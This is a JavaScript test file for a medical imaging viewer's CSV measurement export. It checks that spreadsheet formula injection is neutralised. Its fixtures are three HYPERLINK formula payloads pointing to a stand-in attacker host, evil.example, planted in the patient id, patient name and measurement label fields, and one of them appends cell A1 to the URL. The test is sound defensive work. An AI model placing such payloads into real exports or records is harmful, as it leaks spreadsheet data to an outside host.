import dcmjs from 'dcmjs';

import downloadCSVReport from './downloadCSVReport';
import { DicomMetadataStore } from '../services/DicomMetadataStore/DicomMetadataStore';

const { naturalizeDataset } = dcmjs.data.DicomMetaDictionary;

const patientId = '=HYPERLINK("http://evil.example/id,b"&A1)';
const patientName = '@HYPERLINK("http://evil.example/name,x")';
const measurementLabel = '+HYPERLINK("http://evil.example/label,x")';

function parseCsv(text) {
  const rows = [];
  let row = [];
  let field = '';
  let inQuotes = false;

  for (let i = 0; i < text.length; i++) {
    const character = text[i];
    if (inQuotes) {
      if (character === '"') {
        if (text[i + 1] === '"') {
          field += '"';
          i++;
        } else {
          inQuotes = false;
        }
      } else {
        field += character;
      }
      continue;
    }
    if (character === '"') {
      inQuotes = true;
    } else if (character === ',') {
      row.push(field);
      field = '';
    } else if (character === '\n') {
      row.push(field);
      rows.push(row);
      row = [];
      field = '';
    } else if (character !== '\r') {
      field += character;
    }
  }

  if (field.length || row.length) {
    row.push(field);
    rows.push(row);
  }
  return rows;
}

describe('measurement CSV formula injection', () => {
  const originalClick = HTMLAnchorElement.prototype.click;
  const originalCreateElement = document.createElement.bind(document);
  let href;

  beforeEach(() => {
    href = undefined;
    HTMLAnchorElement.prototype.click = () => undefined;
    document.createElement = tagName => {
      const element = originalCreateElement(tagName);
      if (String(tagName).toLowerCase() === 'a') {
        const realSetAttribute = element.setAttribute.bind(element);
        element.setAttribute = (name, value) => {
          if (name === 'href') {
            href = value;
          }
          return realSetAttribute(name, value);
        };
        element.click = () => undefined;
      }
      return element;
    };
  });

  afterEach(() => {
    HTMLAnchorElement.prototype.click = originalClick;
    document.createElement = originalCreateElement;
  });

  it('neutralizes formula characters from the stored patient id and measurement label', () => {
    const studyUid = `1.2.826.0.1.3680043.10.900.${Date.now()}`;
    const seriesUid = `${studyUid}.1`;
    const sopUid = `${studyUid}.2`;
    const instance = naturalizeDataset({
      '00080018': { vr: 'UI', Value: [sopUid] },
      '00080020': { vr: 'DA', Value: ['20240101'] },
      '00080060': { vr: 'CS', Value: ['CT'] },
      '00100010': { vr: 'PN', Value: [{ Alphabetic: patientName }] },
      '00100020': { vr: 'LO', Value: [patientId] },
      '0020000D': { vr: 'UI', Value: [studyUid] },
      '0020000E': { vr: 'UI', Value: [seriesUid] },
    });
    DicomMetadataStore.addInstances([instance]);

    downloadCSVReport([
      {
        uid: 'measurement-formula',
        referenceStudyUID: studyUid,
        referenceSeriesUID: seriesUid,
        SOPInstanceUID: sopUid,
        label: measurementLabel,
        getReport: () => ({ columns: ['Length'], values: ['1.25'] }),
      },
    ]);

    expect(href.startsWith('data:text/csv;charset=utf-8,')).toBe(true);
    const csv = decodeURI(href.slice('data:text/csv;charset=utf-8,'.length));
    const cells = parseCsv(csv).flat();
    for (const cell of cells) {
      expect(cell).not.toMatch(/^[=+\-@\t\r]/);
    }
    for (const payload of [patientId, patientName, measurementLabel]) {
      expect(cells.some(cell => cell.includes(payload))).toBe(true);
    }
  });
});
